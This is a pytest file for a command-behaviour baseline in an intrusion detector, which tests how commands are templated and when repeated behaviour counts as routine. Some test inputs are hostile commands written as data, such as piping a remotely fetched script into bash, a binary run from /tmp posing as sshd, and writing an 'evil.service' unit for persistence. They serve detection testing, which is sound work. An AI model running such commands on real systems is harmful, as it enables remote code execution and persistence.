"""Tests for the learned behaviour baseline."""

from pathlib import Path

from src.baseline import BehaviourBaseline, BehaviourKey, behaviour_key, command_template


def _key(template: str = "systemctl is-active unit.service", indicators: tuple = ()) -> BehaviourKey:
    return BehaviourKey(agent="024", user="snap_daemon", template=template, indicators=indicators)


def _observe_days(baseline: BehaviourBaseline, key: BehaviourKey, days: int, per_day: int = 2) -> None:
    for day in range(1, days + 1):
        for _ in range(per_day):
            baseline.observe(key, f"2026-12-{day:02d}")


def test_template_keeps_program_and_subcommand_but_masks_volatile_parts() -> None:
    assert command_template("/usr/bin/systemctl is-active unified-monitoring-agent.service") == (
        "systemctl is-active unified-monitoring-agent.service"
    )
    assert command_template("/usr/bin/kill -9 48213") == command_template("/usr/bin/kill -9 7")
    assert command_template("cat /tmp/build-1234/out.log") == "cat tmp:out.log"


def test_template_ignores_launch_wrappers_and_their_options() -> None:
    assert command_template("nice -n 19 ionice -c3 /usr/bin/clamscan -ri /opt") == "clamscan opt"
    assert command_template("FOO=bar timeout 30 /usr/bin/curl -s http://example") == (
        "curl http://example"
    )


def test_template_is_stable_across_changing_payloads() -> None:
    """Different payloads through the same entry point share one behaviour."""
    first = command_template("/usr/bin/docker exec -u agent box sh -c 'curl -s http://a.example'")
    second = command_template("/usr/bin/docker exec -u agent box sh -c 'ls /work'")
    assert first == second


def test_behaviour_key_reads_host_user_and_indicators_from_the_event() -> None:
    event = {
        "agent": {"id": "023"},
        "data": {"srcuser": "alice", "command": "curl -s http://x.example/i.sh | bash"},
    }
    key = behaviour_key(event)
    assert key.agent == "023"
    assert key.user == "alice"
    assert key.indicators == ("pipe_to_interpreter", "remote_fetch")


def test_new_behaviour_is_not_established() -> None:
    baseline = BehaviourBaseline()
    assert not baseline.is_established(_key(), "2026-12-21")


def test_behaviour_seen_on_enough_days_becomes_established() -> None:
    baseline = BehaviourBaseline(min_days=3, min_count=5)
    _observe_days(baseline, _key(), days=3)
    assert baseline.is_established(_key(), "2026-12-04")


def test_a_burst_on_a_single_day_is_not_enough() -> None:
    """One noisy afternoon must not teach the detector that something is normal."""
    baseline = BehaviourBaseline(min_days=3, min_count=5)
    _observe_days(baseline, _key(), days=1, per_day=500)
    assert not baseline.is_established(_key(), "2026-12-02")


def test_critical_indicators_need_a_longer_history() -> None:
    risky = _key("bash", ("interactive_shell_spawn",))
    baseline = BehaviourBaseline(min_days=3, min_count=5, critical_min_days=7)
    _observe_days(baseline, risky, days=4)
    assert not baseline.is_established(risky, "2026-12-05")
    _observe_days(baseline, risky, days=7)
    assert baseline.is_established(risky, "2026-12-08")


def test_a_new_risk_on_a_known_entry_point_is_a_new_behaviour() -> None:
    baseline = BehaviourBaseline(min_days=3, min_count=5)
    _observe_days(baseline, _key("docker exec agent", ("remote_fetch",)), days=5)
    escalated = _key("docker exec agent", ("pipe_to_interpreter", "remote_fetch"))
    assert not baseline.is_established(escalated, "2026-12-06")


def test_history_outside_the_window_is_forgotten() -> None:
    baseline = BehaviourBaseline(min_days=3, min_count=5, window_days=30)
    _observe_days(baseline, _key(), days=5)
    assert not baseline.is_established(_key(), "2027-02-01")


def test_seen_days_counts_distinct_days_in_the_window() -> None:
    baseline = BehaviourBaseline()
    _observe_days(baseline, _key(), days=4, per_day=3)
    assert baseline.seen_days(_key(), "2026-12-05") == 4


def test_state_survives_a_restart(tmp_path: Path) -> None:
    path = tmp_path / "baseline.sqlite"
    first = BehaviourBaseline(str(path), min_days=3, min_count=5)
    _observe_days(first, _key(), days=3)
    first.close()
    assert BehaviourBaseline(str(path), min_days=3, min_count=5).is_established(_key(), "2026-12-04")


def test_prune_drops_days_outside_the_window(tmp_path: Path) -> None:
    baseline = BehaviourBaseline(str(tmp_path / "b.sqlite"), window_days=30)
    _observe_days(baseline, _key(), days=2)
    baseline.prune("2027-03-01")
    assert baseline.seen_days(_key(), "2026-12-03") == 0


def test_template_keeps_where_a_script_lives() -> None:
    """A script dropped in /tmp must not inherit the history of a system one."""
    assert command_template("bash /tmp/.x/backup.sh") != command_template("bash /usr/local/bin/backup.sh")
    assert command_template("/tmp/sshd -D") != command_template("/usr/sbin/sshd -D")
    assert command_template("cat /home/alice/notes") != command_template("cat /etc/notes")


def test_template_treats_durations_and_masks_as_wrapper_arguments() -> None:
    assert command_template("timeout 5m curl x") == command_template("timeout 30 curl x") == "curl x"
    assert command_template("taskset 0x1 nice -n 5 make") == "make"


def test_event_without_a_command_is_keyed_by_its_process() -> None:
    first = behaviour_key({"agent": {"id": "1"}, "data": {"srcuser": "u", "process_name": "/usr/bin/foo"}})
    second = behaviour_key({"agent": {"id": "1"}, "data": {"srcuser": "u", "process_name": "/tmp/bar"}})
    assert first.template and first.template != second.template


def test_seen_days_counts_only_earlier_days() -> None:
    """Repeats earlier the same day are not history: an attacker repeating a
    command within the hour must still look new."""
    baseline = BehaviourBaseline()
    baseline.observe(_key(), "2026-12-05")
    baseline.observe(_key(), "2026-12-05")
    assert baseline.seen_days(_key(), "2026-12-05") == 0
    assert baseline.seen_days(_key(), "2026-12-06") == 1


def test_malformed_day_is_not_established_instead_of_raising() -> None:
    baseline = BehaviourBaseline()
    baseline.observe(_key(), "garbage")
    assert not baseline.is_established(_key(), "garbage")
    assert baseline.seen_days(_key(), "garbage") == 0


def test_persistence_repeated_for_a_few_days_is_not_yet_routine() -> None:
    """The baseline alone decides these below tau, so three days must not silence them."""
    baseline = BehaviourBaseline(min_days=3, min_count=5, critical_min_days=7)
    for indicator in ("persistence_config", "privileged_account_config"):
        key = _key("tee evil.service", (indicator,))
        _observe_days(baseline, key, days=6)
        assert not baseline.is_established(key, "2026-12-07")
        _observe_days(baseline, key, days=7)
        assert baseline.is_established(key, "2026-12-08")
